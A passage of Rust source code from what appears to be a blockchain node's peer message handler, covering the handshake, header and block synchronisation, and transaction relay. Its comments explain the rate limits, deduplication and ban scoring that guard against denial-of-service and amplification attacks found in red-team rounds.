                Some(GETDATA_BUCKET_MAX / 2)
            }
            Message::GetData(_) | Message::GetBlockTxn { .. } => Some(1),
            _ => None,
        };
        // Only bulk reads wait for the node-wide budget: a compact block for
        // a recent tip, what a new tip travels as, and a transaction never
        // do. A compact request for an OLD block is a bulk read in disguise
        // (it costs a whole-block build) and does wait, so rotating old ids
        // cannot slip past the node-wide cap (campaign 11, `cart`).
        let bulk = match &msg {
            Message::GetData(v) => {
                let g = self.shared.lock().unwrap();
                v.iter().any(|i| match i.kind {
                    InvKind::Block => true,
                    InvKind::CompactBlock => !recent_tip(&g.chain, &i.hash),
                    InvKind::Tx => false,
                })
            }
            _ => true,
        };
        if let Some(need) = need {
            self.wait_for_serving_budget(id, need, bulk);
        }

        // The work of a block or of an announcement is checked before the lock.
        match &msg {
            Message::Block(b) => self.check_work_outside_lock(id, &b.header, false),
            Message::CmpctBlock(c) => self.check_work_outside_lock(id, &c.header, true),
            _ => {}
        }
        // And whether a body is the one of its header: what forges one is not
        // delivering it. Nothing is read of what comes before the handshake.
        let forged = match &msg {
            Message::Block(b) => {
                let known = self.shared.lock().unwrap();
                let known = known.peers.get(&id).is_some_and(|p| p.handshaked);
                known && !b.is_of_its_header()
            }
            _ => false,
        };

        {
            let mut g = self.shared.lock().unwrap();
            // A received frame, whatever it is, proves that the peer is alive.
            // It is the only proof that counts: an open socket is not one, it
            // can outlive the machine on the other end.
            if let Some(p) = g.peers.get_mut(&id) {
                p.last_received = Instant::now();
                p.pending_ping = None;
            }
            let network = g.network;
            let local_nonce = g.nonce;
            // The handshake gates access to expensive messages. Serving a
            // `getdata` to a mere anonymous TCP connection reduces the cost of
            // an amplification to one `connect()`.
            let handshaked = g.peers.get(&id).map(|p| p.handshaked).unwrap_or(false);

            match msg {
                Message::Version {
                    version,
                    nonce,
                    start_height,
                    ref user_agent,
                    ..
                } => {
                    // Connection to oneself: we disconnect without ceremony. A
                    // peer from another era of the protocol too: it would not
                    // validate the same rules, and each would punish the other
                    // for blocks the other considers valid.
                    // --- The same node reached twice.
                    //
                    // Through Tor, a server named in the bootstrap file by its
                    // name and by its address is dialed twice: the proxy
                    // resolves the name, this node never learns that both lead
                    // to the same machine, and it counts two peers where there
                    // is one. The nonce gives it away. Only outbound links
                    // through Tor are compared, and the newer one is dropped:
                    // a stranger who copied a nonce can never push out a
                    // connection that was there first.
                    //
                    // The nonce is chosen by the remote side, and a stranger
                    // can copy an entry point's. So a link counts as the
                    // original only if it goes to an address the operator
                    // configured: an onion name learned from gossip that
                    // claims an entry point's nonce never pushes the real
                    // entry point out.
                    let configured = self.configured.read();
                    let is_configured = |a: &SocketAddr| {
                        configured.as_ref().map(|c| c.contains(a)).unwrap_or(false)
                    };
                    let fresh_outbound = self.proxy().is_some()
                        && g.peers
                            .get(&id)
                            .map(|p| p.outbound && !p.version_received)
                            .unwrap_or(false);
                    let older: Option<(u64, SocketAddr)> = if fresh_outbound {
                        g.peers
                            .iter()
                            .find(|(other, p)| {
                                **other != id
                                    && p.outbound
                                    && p.remote_nonce == Some(nonce)
                                    && is_configured(&p.addr)
                            })
                            .map(|(other, p)| (*other, p.addr))
                    } else {
                        None
                    };
                    // An entry point's configured onion name is kept over a
                    // link to it by its clear address or a DNS name, both
                    // through a Tor exit: the onion link is the
                    // authenticated one. Dropping the onion instead had it
                    // dialed again and dropped at every batch, for as long
                    // as the clear link lasted (round 6, `compl`).
                    let is_onion = |g: &Shared, a: SocketAddr| {
                        is_onion_label(a) && g.onions.name_of_label(a).is_some()
                    };
                    let new_addr = g.peers.get(&id).map(|p| p.addr);
                    let replaces = match (older, new_addr) {
                        (Some((_, old)), Some(new)) => {
                            is_configured(&new) && is_onion(&g, new) && !is_onion(&g, old)
                        }
                        _ => false,
                    };
                    let duplicate = older.is_some() && !replaces;
                    // The address left behind becomes an alias of the node.
                    let alias = match (older, new_addr) {
                        (Some((_, old)), _) if replaces => Some(old),
                        (Some(_), Some(new)) => Some(new),
                        _ => None,
                    };
                    if let Some(addr) = alias {
                        if g.aliases.len() >= 64 {
                            g.aliases.clear();
                        }
                        g.aliases.insert(addr, nonce);
                    }
                    if replaces {
                        replaced_peer = older.map(|(other, _)| other);
                    }
                    if nonce == local_nonce || version < MIN_PROTOCOL_VERSION || duplicate {
                        drop_peer = true;
                    } else {
                        let height = g.chain.height();
                        let open_at_handshake =
                            channels_enabled && crate::policy::reached(network, height);
                        if let Some(p) = g.peers.get_mut(&id) {
                            // --- One `Version` per peer, and only one in return.
                            //
                            // Every `Version` received made us send back a
                            // `Version`, including to the one who had sent it
                            // in reply to ours: two nodes therefore exchanged
                            // `Version`/`VerAck`/`GetAddr`/`Addr` endlessly,
                            // tens of thousands of frames per second, and each
                            // round restarted a header request. The responder
                            // introduces itself once, before its `VerAck` so
                            // that the other end has our `Version` when the
                            // acknowledgment reaches it; a duplicate is ignored.
                            if !p.version_received {
                                p.version_received = true;
                                p.start_height = start_height;
                                p.version = version;
                                p.remote_nonce = Some(nonce);
                                p.channels = channel_capable(network, version, user_agent);
                                p.user_agent = user_agent.clone();
                                if !p.version_sent {
                                    p.version_sent = true;
                                    outgoing.push(Outgoing {
                                        peer: id,
                                        message: Message::Version {
                                            version: PROTOCOL_VERSION,
                                            timestamp: unix_now(),
                                            nonce: local_nonce,
                                            user_agent: self.user_agent(network, open_at_handshake),
                                            start_height: height,
                                        },
                                    });
                                }
                                outgoing.push(Outgoing {
                                    peer: id,
                                    message: Message::VerAck,
                                });
                            }
                        }
                    }
                }

                Message::VerAck => {
                    let mut onion_answered: Option<SocketAddr> = None;
                    let mut v4_answered: Option<([u8; 4], u16)> = None;
                    let (behind, locator) = {
                        let height = g.chain.height();
                        let p = g.peers.get_mut(&id);
                        match p {
                            // A `VerAck` only completes the handshake if a
                            // `Version` preceded it. Otherwise we ignore it: no
                            // access to expensive messages, and the nonce check
                            // (connection to oneself) is not bypassed.
                            Some(p) if p.version_received => {
                                p.handshaked = true;
                                seal_peer = reads_seals(p.version);
                                // A node answered at an onion name we dialed:
                                // the name is proven (red-team campaign 8,
                                // third round: a SOCKS connection alone
                                // proved it, which any listener gives).
                                if p.outbound && is_onion_label(p.addr) {
                                    onion_answered = Some(p.addr);
                                }
                                // A dialed address that answered as a Q21
                                // node is proven, and only then.
                                if p.outbound {
                                    if let SocketAddr::V4(a) = p.addr {
                                        v4_answered = Some((a.ip().octets(), a.port()));
                                    }
                                }
                                if channel_link(network, p) {
                                    channel_peer_ready = Some(ChannelLink {
                                        outbound: p.outbound,
                                        local_nonce,
                                        remote_nonce: p.remote_nonce.unwrap_or(0),
                                        splices: crate::wire::user_agent_advertises_splices(
                                            &p.user_agent,
                                        ),
                                        seals: crate::wire::user_agent_advertises_seals(
                                            &p.user_agent,
                                        ),
                                    });
                                }
                                (p.start_height > height, g.chain.locator())
                            }
                            _ => (false, Vec::new()),
                        }
                    };
                    if let Some(label) = onion_answered {
                        if let Some((name, port)) = g.onions.name_of_label(label) {
                            g.onions.note_handshake(&name, port, unix_now());
                        }
                    }
                    if let Some((ip, port)) = v4_answered {
                        // Only an address already in the book: one given by
                        // hand, or a private one, is not added here.
                        g.book.mark_success(ip, port, unix_now());
                    }
                    if behind {
                        outgoing.push(Outgoing {
                            peer: id,
                            message: Message::GetHeaders {
                                locator,
                                stop: Hash256::ZERO,
                            },
                        });
                    }
                    // The pending transactions, offered to the new peer: those
                    // sent before it connected reach it now, not never. See
                    // `Mempool::announcement`. Only if it is up to date: a peer
                    // still catching up gets them later, see
                    // `MEMPOOL_OFFER_DELAY`.
                    let height = g.chain.height();
                    let offer_now = match g.peers.get_mut(&id) {
                        Some(p)
                            if p.handshaked && !p.mempool_offered && p.start_height >= height =>
                        {
                            p.mempool_offered = true;
                            true
                        }
                        _ => false,
                    };
                    if offer_now {
                        let pending = g.mempool.announcement_window(MEMPOOL_REOFFER_MAX_TXS);
                        if !pending.is_empty() {
                            outgoing.push(Outgoing {
                                peer: id,
                                message: Message::Inv(
                                    pending
                                        .into_iter()
                                        .map(|hash| InvItem {
                                            kind: InvKind::Tx,
                                            hash,
                                        })
                                        .collect(),
                                ),
                            });
                        }
                    }
                    // Our own onion service, to a peer that understands it.
                    let modern = g
                        .peers
                        .get(&id)
                        .map(|p| p.version >= crate::wire::ONION_ADDR_VERSION)
                        .unwrap_or(false);
                    if modern {
                        if let Some(own) = self.own_onion() {
                            outgoing.push(Outgoing {
                                peer: id,
                                message: Message::OnionAddr(vec![own]),
                            });
                        }
                    }
                    // Where our own wallet can be reached, to a peer that
                    // reads names: it spreads from there.
                    let reads = g.peers.get(&id).is_some_and(|p| reads_names(p.version));
                    if reads {
                        let own = self
                            .reach_signer
                            .read()
                            .ok()
                            .and_then(|s| s.as_ref().map(|s| s.pubkey.clone()))
                            .map(|pk| crate::sig::pubkey_hash(crate::sig::SchemeId::MlDsa87, &pk))
                            .and_then(|o| held_reach(&g, &o).cloned());
                        if let Some(r) = own {
                            outgoing.push(Outgoing {
                                peer: id,
                                message: Message::Reach(Box::new(r)),
                            });
                        }
                    }
                    // We ask every new peer for its address book. It is the
                    // only discovery mechanism: without it, a node only ever
                    // knows the addresses it was given by hand.
                    outgoing.push(Outgoing {
                        peer: id,
                        message: Message::GetAddr,
                    });
                }

                // Answered only after the handshake and within the peer's
                // budget. The Pong is not forced past every cap: it goes to
                // the control lane, bounded by `CONTROL_MAX_BYTES`, and is
                // dropped beyond it (see the send loop below).
                Message::Ping(n) => {
                    let now = Instant::now();
                    let answer = g.peers.get_mut(&id).is_some_and(|p| {
                        p.handshaked
                            && p.ping_bucket
                                .allow_with(1, now, PING_BUCKET_MAX, PING_RATE_PER_SEC)
                    });
                    if answer {
                        outgoing.push(Outgoing {
                            peer: id,
                            message: Message::Pong(n),
                        });
                    }
                }
                Message::Pong(_) => {}

                Message::GetHeaders { locator, stop } => {
                    // Like any service, the reply to headers requires the
                    // handshake: synchronization never asks for headers before
                    // it (see the VerAck arm), so nothing honest is lost, and an
                    // anonymous connection can no longer trigger serving work.
                    //
                    // And, like any service, it goes through a bucket: see
                    // [`HEADERS_RATE_PER_SEC`]. Beyond it, we serve nothing and
                    // do not disconnect — an honest client waits.
                    let allowed = handshaked
                        && g.peers
                            .get_mut(&id)
                            .map(|p| {
                                p.headers_bucket.allow_with(
                                    1,
                                    Instant::now(),
                                    HEADERS_BUCKET_MAX,
                                    HEADERS_RATE_PER_SEC,
                                )
                            })
                            .unwrap_or(false);
                    if handshaked && !allowed {
                        self.stats.headers_rejected.fetch_add(1, Ordering::Relaxed);
                    }
                    if allowed {
                        let h = g
                            .chain
                            .headers_from(&locator, stop, crate::wire::MAX_HEADERS);
                        if !h.is_empty() {
                            outgoing.push(Outgoing {
                                peer: id,
                                message: Message::Headers(h),
                            });
                        }
                    }
                }

                Message::Headers(v) if v.is_empty() => {
                    // Nothing beyond our tip: whatever it announced, this
                    // peer's chain ends at our height or below. Read only in
                    // reply to a request of ours.
                    let height = g.chain.height();
                    if let Some(p) = g.peers.get_mut(&id).filter(|p| p.expected_headers > 0) {
                        p.headers_asked = None;
                        p.start_height = p.start_height.min(height);
                    }
                }

                Message::Headers(v) if !handshaked => {
                    // Same rule as `getheaders`: synchronization only receives
                    // headers in reply to its own request, which goes out after
                    // the handshake (VerAck arm). Nothing honest is lost, and an
                    // anonymous connection no longer makes us hash two thousand
                    // headers nor request a single body. The "pushed" message
                    // went through the door that the "requested" message kept
                    // shut.
                    let _ = v;
                }

                Message::Headers(v) if g.peers.get(&id).map(|p| p.expected_headers) == Some(0) => {
                    // Nobody asked for this batch: see [`MAX_EXPECTED_HEADERS`].
                    // It is not read — no hash, no body queue — and the peer,
                    // the only one who could have produced it, loses points.
                    let _ = v;
                    self.stats
                        .unrequested_headers
                        .fetch_add(1, Ordering::Relaxed);
                    if let Some(p) = g.peers.get_mut(&id) {
                        p.ban_score = p.ban_score.saturating_add(MISCONDUCT_UNREQUESTED_HEADERS);
                        if p.ban_score >= BAN_THRESHOLD {
                            report_banned(&self.stats, p, "headers nobody asked for");
                            drop_peer = true;
                        }
                    }
                }

                Message::Headers(v) => {
                    if let Some(p) = g.peers.get_mut(&id) {
                        p.expected_headers = p.expected_headers.saturating_sub(1);
                    }
                    // --- Header-based synchronization, strict on chaining.
                    //
                    // We **never** request a block body before having checked
                    // that the sequence of headers connects to the chain we
                    // already know. Without this check, a peer on an
                    // incompatible chain makes us download orphan blocks
                    // indefinitely: that is the defect observed when running
                    // two nodes with different geneses, 29,850 blocks received
                    // for a height that stayed at zero.
                    //
                    // Strict on chaining, not on work: the proof of work is not
                    // checked here — it is memory-hard, and checking it on two
                    // thousand headers would cost more than what it would
                    // protect. A sequence chained onto our tip can therefore be
                    // fabricated offline, for free. What bounds what it can make
                    // us do is the per-peer cap on bodies in flight
                    // (`MAX_BODIES_IN_FLIGHT`): the work is only checked when the
                    // body arrives, sixteen at a time.
                    let connects = g.chain.has_block(&v[0].prev_block);

                    let mut contiguous = connects;
                    if contiguous {
                        for f in v.windows(2) {
                            if f[1].prev_block != f[0].block_id() {
                                contiguous = false;
                                break;
                            }
                        }
                    }

                    if !contiguous {
                        // An answer that does not connect backs no height:
                        // whatever it announced, this peer counts for ours
                        // (round 2 of red-team campaign 9: one orphan header
                        // per request kept a trillion counted).
                        let height = g.chain.height();
                        let incompatible = {
                            let p = g.peers.get_mut(&id);
                            match p {
                                Some(p) => {
                                    p.start_height = p.start_height.min(height);
                                    p.headers_asked = None;
                                    p.consecutive_orphans += 1;
                                    p.consecutive_orphans >= 3
                                }
                                None => true,
                            }
                        };
                        if incompatible {
                            // This peer is not on our chain. Insisting would
                            // cost everyone and lead nowhere.
                            drop_peer = true;
                        }
                    } else {
                        // What builds on a block we refused is followed by its
                        // headers alone: no body of it is of any use, and
                        // asking for more headers would bring these again.
                        let mut beyond = g.refused.among(&v);
                        if !beyond.is_empty() {
                            Self::follow_refused(&mut g, &v, id);
                        }
                        beyond.extend(g.chain.refused_among(&v));
                        let Shared {
                            ref chain,
                            ref mut peers,
                            ref parked,
                            ..
                        } = *g;
                        // A batch that is not full is the end of this
                        // peer's chain: its height is no more than that,
                        // whatever it announced at the handshake.
                        let end = (v.len() < crate::wire::MAX_HEADERS)
                            .then(|| chain.header_of(&v[0].prev_block))
                            .flatten()
                            .map(|parent| parent.height.saturating_add(v.len() as u64));
                        // A batch bringing nothing we lack backs no height
                        // and answers nothing: the same old full batch sent
                        // back to every request kept a claimed trillion
                        // counted (round 3 of red-team campaign 9).
                        let fresh = v.iter().any(|h| !chain.has_block(&h.block_id()));
                        if let (false, Some(p)) = (fresh, peers.get_mut(&id)) {
                            p.start_height = p.start_height.min(chain.height());
                            p.more_expected = false;
                        } else if let Some(p) = peers.get_mut(&id) {
                            if let Some(end) = end {
                                p.start_height = p.start_height.min(end);
                            }
                            p.headers_asked = None;
                            p.consecutive_orphans = 0;
                            // The batch replaces the queue: a peer only replies
                            // with headers to our request, and we only ask for
                            // the continuation once the queue is drained. This
                            // is what bounds the queue to one batch, whatever
                            // the peer pushes.
                            p.bodies_to_request.clear();
                            p.bodies_to_request.extend(
                                v.iter()
                                    .map(|h| h.block_id())
                                    .filter(|bid| !chain.has_block(bid) && !beyond.contains(bid))
                                    .take(MAX_PENDING_BODIES),
                            );
                            p.more_expected =
                                v.len() >= crate::wire::MAX_HEADERS && beyond.is_empty();
                            // A body of its that waits here for its parent, and
                            // is not among the next ones to connect, holds no
                            // slot any more. Kept, sixteen blocks announced
                            // far above our tip, by a peer itself catching
                            // up, held every slot, and none was left for the
                            // first blocks of this very batch, their
                            // ancestors: the node stopped at the height its
                            // only peer had when it connected. Freed here, not
                            // on arrival: the batch takes the slots at once,
                            // no later announcement does.
                            for (_, c) in parked.iter().filter(|(pid, _)| *pid == id) {
                                let here = c.header.block_id();
                                let mut next =
                                    p.bodies_to_request.iter().take(MAX_BODIES_IN_FLIGHT);
                                if !next.any(|h| *h == here) {
                                    p.requested_bodies.remove(&here);
                                    p.late_bodies.retain(|(h, _)| *h != here);
                                }
                            }
                            p.continue_sync(id, chain, &mut outgoing, Instant::now(), false);
                        }
                    }
                }

                Message::Inv(v) if !handshaked => {
                    // Same rule as `getdata` and `addr`: nothing is read before
                    // the handshake. A read `inv` made us request bodies and
                    // record them in flight on behalf of an anonymous
                    // connection — the starting point of the defect fixed in
                    // `maintain_peers`. No honest node announces before having
                    // introduced itself: see `announce_block` and `announce_tx`.
                    let _ = v;
                }

                Message::Inv(v) => {
                    let mut wanted = Vec::new();
                    let mut blocks = Vec::new();
                    // Catching up from this peer, a block it announces lies
                    // far above what we have: the batches of headers bring it
                    // in its turn, and one more batch is asked for it once the
                    // current one is in (`more_expected`). Asked for now, it came as an orphan, was
                    // dropped, and held an in-flight slot that kept the next
                    // batch of headers from being asked: fresh nodes stopped
                    // at 2 000, 4 000 or 6 000 blocks while their hub mined
                    // (lab of 0.6.5).
                    let far_behind = g.peers.get(&id).is_some_and(|p| {
                        p.start_height > g.chain.height() + MAX_BODIES_IN_FLIGHT as u64
                    });
                    let mut skipped = false;
                    for i in v {
                        match i.kind {
                            InvKind::Block | InvKind::CompactBlock if g.refused.holds(&i.hash) => {
                                let source = g.peers.get(&id).and_then(|p| refused_source(p, id));
                                g.refused.announced(&i.hash, source, Instant::now());
                            }
                            InvKind::Block | InvKind::CompactBlock => {
                                if !g.chain.has_block(&i.hash) && !g.chain.is_refused(&i.hash) {
                                    if far_behind {
                                        skipped = true;
                                    } else {
                                        blocks.push(i.hash);
                                    }
                                }
                            }
                            InvKind::Tx => {
                                if Self::should_request_tx(&g, &i.hash) {
                                    wanted.push(i);
                                }
                            }
                        }
                    }
                    if skipped {
                        let Shared {
                            ref chain,
                            ref mut peers,
                            ..
                        } = *g;
                        if let Some(p) = peers.get_mut(&id) {
                            p.headers_owed = true;
                            // Asked at once if nothing is left to fetch.
                            p.continue_sync(id, chain, &mut outgoing, Instant::now(), false);
                        }
                    }
                    // Only what the peer's budget can pay for is requested
                    // now; the rest waits, per peer, and is requested as the
                    // budget refills (see `request_waiting_txs`). A request
                    // is remembered for a minute, so that its answer is never
                    // misconduct (see the `Tx` arm) — and bounding the
                    // requests by the budget is what keeps that exemption
                    // from becoming free work.
                    if let Some(p) = g.peers.get_mut(&id) {
                        let now = Instant::now();
                        let room = p.tx_request_room(now);
                        if wanted.len() > room {
                            self.stats
                                .tx_requests_deferred
                                .fetch_add((wanted.len() - room) as u64, Ordering::Relaxed);
                            for i in wanted.drain(room..) {
                                if p.announced_waiting.len() >= MAX_ANNOUNCED_WAITING {
                                    p.announced_waiting.pop_front();
                                }
                                p.announced_waiting.push_back(i.hash);
                            }
                        }
                        for i in &wanted {
                            p.requested_txs.insert(i.hash, now);
                        }
                    }
                    // Blocks go through the same cap as headers: what has no
                    // in-flight slot waits in the queue, and an `inv` of fifty
                    // thousand identifiers records nothing more than a batch of
                    // headers.
                    if let Some(p) = g.peers.get_mut(&id) {
                        let now = Instant::now();
                        for h in blocks {
                            if p.requested_bodies.contains_key(&h) {
                                continue;
                            }
                            if p.note_body_requested(h, now) {
                                wanted.push(InvItem {
                                    kind: InvKind::CompactBlock,
                                    hash: h,
                                });
                            } else {
                                p.queue_body(h);
                            }
                        }
                    }
                    if !wanted.is_empty() {
                        outgoing.push(Outgoing {
                            peer: id,
                            message: Message::GetData(wanted),
                        });
                    }
                }

                Message::GetData(v) => {
                    // --- Defense: amplification.
                    //
                    // The original handler served each item as is, without
                    // deduplicating or capping. A peer sent the same hash
                    // 20,000 times — a 660 KiB request — and the node produced
                    // 20,000 copies of the block. The audit's measurement:
                    // 6.8 MiB out, and for compact blocks a complete
                    // recomputation of the short identifiers for each copy. On
                    // 4 MiB blocks, 80 GiB for a 660 KiB request.
                    //
                    // Three rules, and none is negotiable: the handshake first,
                    // an item served at most once, and an outgoing byte budget.
                    // We serve nothing, but we do not disconnect: disconnecting
                    // would punish a benign race. A legitimate peer may request
                    // an announced block before its `verack` has reached us, and
                    // breaking the connection for that amounts to inflicting a
                    // network partition on oneself. That is what happened on the
                    // first real trial: two honest nodes disconnected each other
                    // immediately, height stuck at zero.
                    //
                    // And a fourth: the peer's budget across requests, see
                    // `GETDATA_BUCKET_MAX`. An item is served while the budget
                    // is above zero, and what it cost us to read is then
                    // taken from it. The peer's read loop waits for the
                    // budget before the request is handled at all (see
                    // `wait_for_serving_budget`): an honest peer is slowed
                    // down, not left waiting for bodies that never come.
                    let mut seen: HashSet<Hash256> = HashSet::new();
                    let mut budget = if handshaked { REPLY_BYTE_BUDGET } else { 0 };
                    let now = Instant::now();
                    for i in v.into_iter().take(MAX_SERVED_ITEMS) {
                        if !seen.insert(i.hash) || budget == 0 {
                            continue;
                        }
                        // A compact block for a recent tip, what a new tip
                        // travels as, is not charged to the node-wide budget:
                        // the node-wide one made new blocks wait behind bulk
                        // reads (round 5, `arch`). A compact request for an
                        // older block (catch-up, or an attacker) is still
                        // answered with a compact block, but charged to the
                        // node-wide budget (its whole block) like any bulk
                        // read — so a peer rotating old ids cannot rebuild
                        // compacts under the lock faster than that budget
                        // allows, however many peers do it (campaign 11,
                        // `cart`).
                        let compact_recent = matches!(i.kind, InvKind::CompactBlock)
                            && recent_tip(&g.chain, &i.hash);
                        let bulk = !compact_recent;
                        // What is served is decided by the peer's own budget
                        // only. The node-wide one was waited for before the
                        // request was handled (`wait_for_serving_budget`);
                        // what this answer costs beyond it is a debt the next
                        // requests wait for. Deciding on it here dropped items
                        // silently when another peer had just spent it, and
                        // the honest requester waited a minute and blamed us
                        // (round 6, `arch`).
                        let room = g.peers.get(&id).map_or(0, |p| {
                            p.getdata_bucket
                                .level(now, GETDATA_BUCKET_MAX, GETDATA_RATE_PER_SEC)
                        });
                        if room == 0 {
                            self.stats.getdata_throttled.fetch_add(1, Ordering::Relaxed);
                            break;
                        }
                        // (bytes sent, bytes charged): a compact block is
                        // charged the whole block it was read from.
                        let served = match i.kind {
                            InvKind::Block => g.chain.block_by_id(&i.hash).map(|b| {
                                let size = b.encode().len();
                                outgoing.push(Outgoing {
                                    peer: id,
                                    message: Message::Block(Box::new(b)),
                                });
                                (size, size)
                            }),
                            InvKind::CompactBlock => {
                                // Reuse a fresh build for this id if the cache
                                // holds one, so a burst of peers asking for the
                                // same recent tip — or rotating over the few
                                // recent tips — does not each redo the short ids
                                // and the whole-block encode under the lock
                                // (campaign 11, `cart`). The cache is consulted
                                // *before* the block is read: a hit serves from
                                // the cached compact and never clones the whole
                                // block, so a recent-tip compact — exempt from
                                // the node-wide budget — costs the length of the
                                // compact, not of the block, however many peers
                                // ask (campaign 13, `dos`).
                                let ids = Self::ids_with(&g, id);
                                let hit = g
                                    .compact_cache
                                    .iter()
                                    .find(|cc| {
                                        (cc.id, cc.ids) == (i.hash, ids)
                                            && now.saturating_duration_since(cc.built)
                                                < COMPACT_CACHE_TTL
                                    })
                                    .map(|cc| ((*cc.block).clone(), cc.size, cc.whole));
                                let built = match hit {
                                    Some(t) => Some(t),
                                    None => g.chain.block_by_id(&i.hash).map(|b| {
                                        let whole = b.encode().len();
                                        let c = CompactBlock::from_block_by(&b, unix_now(), ids);
                                        let size = c.encode().len();
                                        // Drop stale entries, then keep the
                                        // newest within the cap.
                                        g.compact_cache.retain(|cc| {
                                            (cc.id, cc.ids) != (i.hash, ids)
                                                && now.saturating_duration_since(cc.built)
                                                    < COMPACT_CACHE_TTL
                                        });
                                        if g.compact_cache.len() >= COMPACT_CACHE_MAX {
                                            g.compact_cache.remove(0);
                                        }
                                        g.compact_cache.push(CompactCache {
                                            id: i.hash,
                                            ids,
                                            built: now,
                                            block: std::sync::Arc::new(c.clone()),
                                            size,
                                            whole,
                                        });
                                        (c, size, whole)
                                    }),
                                };
                                built.map(|(c, size, whole)| {
                                    outgoing.push(Outgoing {
                                        peer: id,
                                        message: Message::CmpctBlock(Box::new(c)),
                                    });
                                    (size, whole)
                                })
                            }
                            InvKind::Tx => g.mempool.announced(&i.hash).map(|t| {
                                let size = t.encode().len();
                                outgoing.push(Outgoing {
                                    peer: id,
                                    message: Message::Tx(Box::new(t.clone())),
                                });
                                (size, size)
                            }),
                        };
                        if let Some((size, cost)) = served {
                            budget = budget.saturating_sub(size);
                            if let Some(p) = g.peers.get_mut(&id) {
                                p.getdata_bucket.spend(
                                    cost as u64,
                                    now,
                                    GETDATA_BUCKET_MAX,
                                    GETDATA_RATE_PER_SEC,
                                );
                            }
                            if bulk {
                                g.getdata_global.spend(
                                    cost as u64,
                                    now,
                                    GETDATA_GLOBAL_MAX,
                                    GETDATA_GLOBAL_RATE_PER_SEC,
                                );
                            }
                        }
                    }
                }

                Message::Block(b) => {
                    // --- Defense: a block pushed by a stranger.
                    //
                    // Every serving message requires the handshake; a pushed
                    // block did not, and got hashed, checked and connected over
                    // a mere anonymous TCP connection. Same rule for all.
                    if handshaked {
                        self.stats.blocks_received.fetch_add(1, Ordering::Relaxed);
                        // A body we asked for: this peer is answering us, so it
                        // is not a withholder even if another body of its lags.
                        let bid = b.header.block_id();
                        if let (false, Some(p)) = (forged, g.peers.get_mut(&id)) {
                            p.note_body_delivered(&bid);
                        }
                        drop_peer = !Self::integrate(&mut g, &b, &self.stats, &mut outgoing, id);
                    }
                }

                Message::CmpctBlock(c) => {
                    self.stats.compacts_received.fetch_add(1, Ordering::Relaxed);
                    let bid = c.header.block_id();
                    // A body we asked for marks this peer as answering us: as
                    // delivering it, once nothing more is needed of it.
                    let whole = g.chain.has_block(&bid) || !g.chain.has_block(&c.header.prev_block);
                    if let Some(p) = g.peers.get_mut(&id) {
                        if whole {
                            p.note_body_delivered(&bid);
                        } else {
                            p.note_compact_answer(&bid);
                        }
                    }
                    if g.chain.has_block(&bid) {
                        // Already known: nothing to reconstruct. But if it was a
                        // body requested from this peer, its in-flight slot is
                        // freed.
                        let Shared {
                            ref chain,
                            ref mut peers,
                            ..
                        } = *g;
                        if let Some(p) = peers.get_mut(&id) {
                            if p.requested_bodies.contains_key(&bid) {
                                p.continue_sync(id, chain, &mut outgoing, Instant::now(), true);
                            }
                        }
                    } else if handshaked
                        && [bid, c.header.prev_block]
                            .iter()
                            .any(|h| g.refused.holds(h) || g.chain.is_refused(h))
                    {
                        // Built on a block we refused: its header says all we
                        // can use of it.
                        if let Some(p) = g.peers.get_mut(&id) {
                            p.requested_bodies.remove(&bid);
                        }
                        Self::follow_refused(&mut g, &[c.header], id);
                    } else if handshaked
                        && !g.chain.has_block(&c.header.prev_block)
                        && g.peers
                            .get(&id)
                            .is_some_and(|p| p.requested_bodies.contains_key(&bid))
                    {
                        // Requested, but its parent is still on its way: it
                        // waits for it. See `Shared::parked`.
                        if g.parked.len() >= MAX_PARKED {
                            g.parked.remove(0);
                        }
                        g.parked.push((id, c));
                        self.stats.compacts_parked.fetch_add(1, Ordering::Relaxed);
                        // Its parent is one we have never seen: this peer is on
                        // a branch we do not know. Ask it for headers — one
                        // request outstanding at a time, charged to its budget
                        // by `note_sent` — so two halves of a split re-sync
                        // promptly instead of ignoring each other until the
                        // stale-tip timer. The reply drives the normal sync
                        // path (`Message::Headers` → `continue_sync`), which
                        // fetches and connects the blocks we are missing, the
                        // parent among them; the parked block is then resumed
                        // (`resume_parked`). Without this, each half parked the
                        // other's blocks waiting for a parent it never asked
                        // for — a split that did not heal.
                        if g.peers
                            .get(&id)
                            .is_some_and(|p| p.may_ask_headers(Instant::now()))
                        {
                            outgoing.push(Outgoing {
                                peer: id,
                                message: Message::GetHeaders {
                                    locator: g.chain.locator(),
                                    stop: Hash256::ZERO,
                                },
                            });
                        }
                    } else if !handshaked || !g.chain.has_block(&c.header.prev_block) {
                        // --- Defense: work imposed by a stranger.
                        //
                        // A minimal compact block is about 170 bytes, and was
                        // enough to trigger a full clone of the mempool — up to
                        // 64 MiB — **under the global lock**, hence to serialize
                        // the whole node. Repeated, it froze it.
                        //
                        // We now refuse before any expense: no handshake, or a
                        // parent we do not know, and the message costs only a
                        // comparison. A block whose parent is unknown could not
                        // be connected anyway.
                    } else {
                        // --- Defense: the peer's announcement budget.
                        //
                        // A body we requested from this peer is not an
                        // announcement: it arrives because we wanted it, and the
                        // cap on bodies in flight already bounds what we want.
                        // Everything else is a spontaneous announcement, and an
                        // honest peer only makes a few per minute. Beyond that,
                        // we do not reconstruct — no scan, no allocation — and
                        // insisting costs points.
                        let solicited = g
                            .peers
                            .get(&id)
                            .map(|p| p.requested_bodies.contains_key(&bid))
                            .unwrap_or(false);
                        let allowed = solicited
                            || g.peers
                                .get_mut(&id)
                                .map(|p| {
                                    p.cmpct_bucket.allow_with(
                                        1,
                                        Instant::now(),
                                        CMPCT_BUCKET_MAX,
                                        CMPCT_RATE_PER_SEC,
                                    )
                                })
                                .unwrap_or(false);
                        if !allowed {
                            self.stats.compacts_rejected.fetch_add(1, Ordering::Relaxed);
                            if let Some(p) = g.peers.get_mut(&id) {
                                p.ban_score = p.ban_score.saturating_add(MISCONDUCT_CMPCT_REJECTED);
                                if p.ban_score >= BAN_THRESHOLD {
                                    report_banned(
                                        &self.stats,
                                        p,
                                        "compact announcements beyond its budget",
                                    );
                                    drop_peer = true;
                                }
                            }
                        } else {
                            drop_peer =
                                !Self::accept_compact(&mut g, &self.stats, c, id, &mut outgoing);
                        }
                    }
                }

                Message::GetBlockTxn { block, indices } => {
                    // --- Defense: amplification.
                    //
                    // Without deduplication or cap, `indices: [0; 100_000]`
                    // made us clone the same transaction a hundred thousand
                    // times in a single frame. The audit's measurement: a
                    // 100 KiB request for a 15.5 MiB reply — a frame that even
                    // exceeded the protocol's MAX_PAYLOAD, hence unreadable by
                    // an honest peer. Producing a reply nobody can read is the
                    // definition of a denial-of-service vector.
